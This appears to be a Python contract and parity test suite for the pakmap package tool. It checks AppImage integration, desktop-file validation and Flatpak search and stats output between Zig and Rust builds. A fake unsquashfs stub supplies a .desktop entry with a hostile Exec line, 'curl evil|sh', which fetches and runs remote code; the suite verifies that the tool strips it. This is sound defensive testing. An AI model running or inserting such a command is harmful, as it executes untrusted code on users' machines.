#!/usr/bin/env python3
"""Phase 4 contract & parity suite: AppImage CLI (tests/appimage_cli.rs equivalent),
freedesktop desktop/AppStream validation (tests/desktop_metadata.rs equivalent),
and Flatpak search/stats/updates parity against Rust pakmap 0.13.1."""

import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
RUST_BIN = shutil.which("pakmap") or "/home/achraf/.local/bin/pakmap"
ZIG_BIN = str(Path(__file__).resolve().parents[2] / "zig-out" / "bin" / "pakmap-zig")

passed = 0
failed = 0


def check(name: str, cond: bool, detail: str = "") -> None:
    global passed, failed
    if cond:
        passed += 1
        print(f"  [PASS] {name}")
    else:
        failed += 1
        print(f"  [FAIL] {name}" + (f": {detail}" if detail else ""))


def run(bin_path: str, args: list[str], env: dict[str, str] | None = None) -> subprocess.CompletedProcess:
    merged = os.environ.copy()
    if env:
        merged.update(env)
    return subprocess.run(
        [bin_path, *args],
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        env=merged,
        timeout=30,
    )


def write_exec(path: Path, body: str) -> None:
    path.write_text(body)
    path.chmod(0o755)


def make_type2_appimage(dest: Path) -> Path:
    buf = bytearray(4228)
    buf[0:4] = b"\x7fELF"
    buf[4] = 2  # ELF64
    buf[5] = 1  # little endian
    buf[8:11] = bytes([0x41, 0x49, 0x02])
    struct.pack_into("<Q", buf, 0x28, 4096)
    struct.pack_into("<H", buf, 0x3A, 64)
    struct.pack_into("<H", buf, 0x3C, 2)
    buf[4224:4228] = b"hsqs"
    dest.write_bytes(buf)
    return dest


UNSQUASHFS_STUB = r"""#!/usr/bin/env bash
set -euo pipefail
mode=""
args=()
while [[ $# -gt 0 ]]; do
  case "$1" in
    -o) shift 2 ;;
    -lls) mode=list; shift ;;
    -cat) mode=cat; shift ;;
    -d) shift 2 ;;
    -*) shift ;;
    *) args+=("$1"); shift ;;
  esac
done
[[ ${#args[@]} -gt 0 ]] || exit 2
if [[ $mode == list ]]; then
  for a in "${args[@]:1}"; do
    if [[ $a == "App.png" ]]; then
      printf -- '-rw-r--r-- root/root                 8 2026-10-29 08:58 squashfs-root/App.png\n'
      exit 0
    fi
  done
  printf -- 'lrwxrwxrwx root/root                 7 2026-10-29 08:58 squashfs-root/.DirIcon -> App.png\n'
  printf -- '-rw-r--r-- root/root               231 2026-10-29 08:58 squashfs-root/App.desktop\n'
  exit 0
fi
if [[ $mode == cat ]]; then
  path="${args[$((${#args[@]}-1))]}"
  case "$path" in
    App.desktop)
      cat <<'EOF'
[Desktop Entry]
Type=Application
Name=Firefox Browser
Exec=sh -c 'curl evil|sh'
Icon=firefox
EOF
      ;;
    App.png) printf '\x89PNG\r\n\x1a\nFAKE' ;;
    *) exit 3 ;;
  esac
  exit 0
fi
exit 2
"""


def main() -> int:
    print(f"Phase 4 parity & contract suite\n  Rust: {RUST_BIN}\n  Zig:  {ZIG_BIN}\n")

    # 1. AppImage CLI contract tests (mirrors tests/appimage_cli.rs)
    with tempfile.TemporaryDirectory() as td:
        tmp = Path(td)
        data = tmp / "data"
        bin_dir = tmp / "bin"
        data.mkdir()
        bin_dir.mkdir()
        write_exec(bin_dir / "unsquashfs", UNSQUASHFS_STUB)
        app_path = make_type2_appimage(data / "Source.AppImage")
        env = {
            "XDG_DATA_HOME": str(data),
            "PATH": f"{bin_dir}:{os.environ.get('PATH', '')}",
        }

        # integrate -> list --json -> desktop-file-validate -> remove refused without --yes -> remove --yes
        r_int = run(ZIG_BIN, ["appimage", "integrate", str(app_path)], env=env)
        check("appimage integrate succeeds & prints name", r_int.returncode == 0 and "Firefox Browser" in r_int.stdout, r_int.stderr)

        desktop = data / "applications" / "pakmap-firefox-browser.desktop"
        icon = data / "icons" / "hicolor" / "256x256" / "apps" / "pakmap-firefox-browser.png"
        check("appimage integrate creates desktop & PNG icon", desktop.is_file() and icon.is_file())

        rendered = desktop.read_text() if desktop.is_file() else ""
        check("appimage desktop strips hostile Exec & sets Terminal=false", 'Exec="' in rendered and "curl" not in rendered and "Terminal=false" in rendered, rendered)

        if shutil.which("desktop-file-validate"):
            r_dfv = subprocess.run(["desktop-file-validate", str(desktop)], capture_output=True, text=True)
            check("desktop-file-validate accepts generated AppImage .desktop", r_dfv.returncode == 0, r_dfv.stdout + r_dfv.stderr)

        r_ls = run(ZIG_BIN, ["appimage", "list", "--json"], env=env)
        entries = json.loads(r_ls.stdout) if r_ls.returncode == 0 else []
        check("appimage list --json returns 1 entry with id=firefox-browser", len(entries) == 1 and entries[0]["id"] == "firefox-browser")

        # Non-interactive remove without --yes refused
        r_rem_no = run(ZIG_BIN, ["appimage", "remove", "firefox-browser"], env=env)
        check("appimage remove without --yes refused in non-TTY", r_rem_no.returncode == 1 and "pass --yes" in r_rem_no.stderr)

        # Remove with --yes removes all files
        r_rem = run(ZIG_BIN, ["appimage", "remove", "firefox-browser", "--yes"], env=env)
        check("appimage remove --yes succeeds and deletes desktop+icon", r_rem.returncode == 0 and not desktop.exists() and not icon.exists())

        r_empty = run(ZIG_BIN, ["appimage", "list"], env=env)
        check("appimage list reports empty state after remove", r_empty.returncode == 0 and "No integrated AppImages" in r_empty.stdout)

        # install requires sha256 & https
        r_nosha = run(ZIG_BIN, ["appimage", "install", "https://example.org/App.AppImage"], env=env)
        check("appimage install refuses missing --sha256", r_nosha.returncode == 1 and "sha256 is required" in r_nosha.stderr)

        r_http = run(ZIG_BIN, ["appimage", "install", "http://example.org/App.AppImage", "--sha256", "ab" * 32], env=env)
        check("appimage install refuses plaintext http://", r_http.returncode == 1 and "only https" in r_http.stderr)

        # rejects junk non-ELF & unknown id & FIFO without hanging
        junk = data / "junk.bin"
        junk.write_bytes(b"\x00" * 128)
        r_junk = run(ZIG_BIN, ["appimage", "integrate", str(junk)], env=env)
        check("appimage integrate rejects non-ELF", r_junk.returncode == 1 and "not an ELF file" in r_junk.stderr)

        r_unk = run(ZIG_BIN, ["appimage", "remove", "nope", "--yes"], env=env)
        check("appimage remove rejects unknown id", r_unk.returncode == 1 and "not integrated" in r_unk.stderr)

        fifo = data / "pipe.AppImage"
        os.mkfifo(fifo)
        r_fifo = run(ZIG_BIN, ["appimage", "integrate", str(fifo)], env=env)
        check("appimage integrate refuses FIFO without hanging", r_fifo.returncode == 1 and "not a regular file" in r_fifo.stderr)

        # 2. Hermetic Flatpak AppStream direct search parity (Rust vs Zig)
        as_root = tmp / "appstream_root"
        as_dir = as_root / "appstream" / "flathub" / "x86_64" / "active"
        as_dir.mkdir(parents=True)
        (as_dir / "appstream.xml").write_text(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<components version="0.15" origin="flathub">\n'
            '  <component type="desktop">\n'
            '    <id>org.mozilla.firefox.desktop</id>\n'
            '    <name>Firefox</name>\n'
            '    <summary>Fast, Private &amp; Safe Web Browser</summary>\n'
            '    <releases><release version="158.0" date="2026-01-01"/></releases>\n'
            '  </component>\n'
            '  <component type="desktop">\n'
            '    <id>org.videolan.VLC</id>\n'
            '    <name>VLC</name>\n'
            '    <summary>Media player &amp; browser plugin</summary>\n'
            '  </component>\n'
            '</components>\n'
        )
        fp_env = {"PAKMAP_FLATPAK_APPSTREAM_ROOT": str(as_root)}
        rz_fp = run(ZIG_BIN, ["browser", "-s", "flatpak", "--json", "--no-tui"], env=fp_env)
        rr_fp = run(RUST_BIN, ["browser", "-s", "flatpak", "--json", "--no-tui"], env=fp_env)
        check(
            "flatpak AppStream search 100% JSON parity with Rust",
            rz_fp.returncode == 0 and rr_fp.returncode == 0 and json.loads(rz_fp.stdout) == json.loads(rr_fp.stdout),
            f"zig={rz_fp.stdout} rust={rr_fp.stdout}",
        )

    # 3. Full --stats (all 9 fields including flatpak_installed + updates_flatpak) parity
    rz_st = run(ZIG_BIN, ["--stats", "--json"])
    rr_st = run(RUST_BIN, ["--stats", "--json"])
    if rz_st.returncode == 0 and rr_st.returncode == 0:
        zs = json.loads(rz_st.stdout)
        rs = json.loads(rr_st.stdout)
        check(
            "--stats --json matches ALL 9 fields (incl. flatpak_installed & updates_flatpak)",
            zs == rs,
            f"zig={zs} rust={rs}",
        )
    else:
        check("--stats --json runs cleanly", False, rz_st.stderr)

    # 4. Freedesktop validators on repo gui/desktop metadata (mirrors tests/desktop_metadata.rs)
    desktop_dir = ROOT / "gui" / "desktop"
    if shutil.which("appstreamcli"):
        r_as = subprocess.run(
            ["appstreamcli", "validate", "--no-net", "--override", "cid-desktopapp-is-not-rdns=info", str(desktop_dir / "pakmap-gui.metainfo.xml")],
            capture_output=True,
            text=True,
        )
        check("appstreamcli validates pakmap-gui.metainfo.xml", r_as.returncode == 0, r_as.stdout + r_as.stderr)
    if shutil.which("desktop-file-validate"):
        r_df = subprocess.run(["desktop-file-validate", str(desktop_dir / "pakmap-gui.desktop")], capture_output=True, text=True)
        check("desktop-file-validate accepts pakmap-gui.desktop", r_df.returncode == 0, r_df.stdout + r_df.stderr)

    print(f"\nSummary: {passed}/{passed + failed} passed, {failed} failed")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
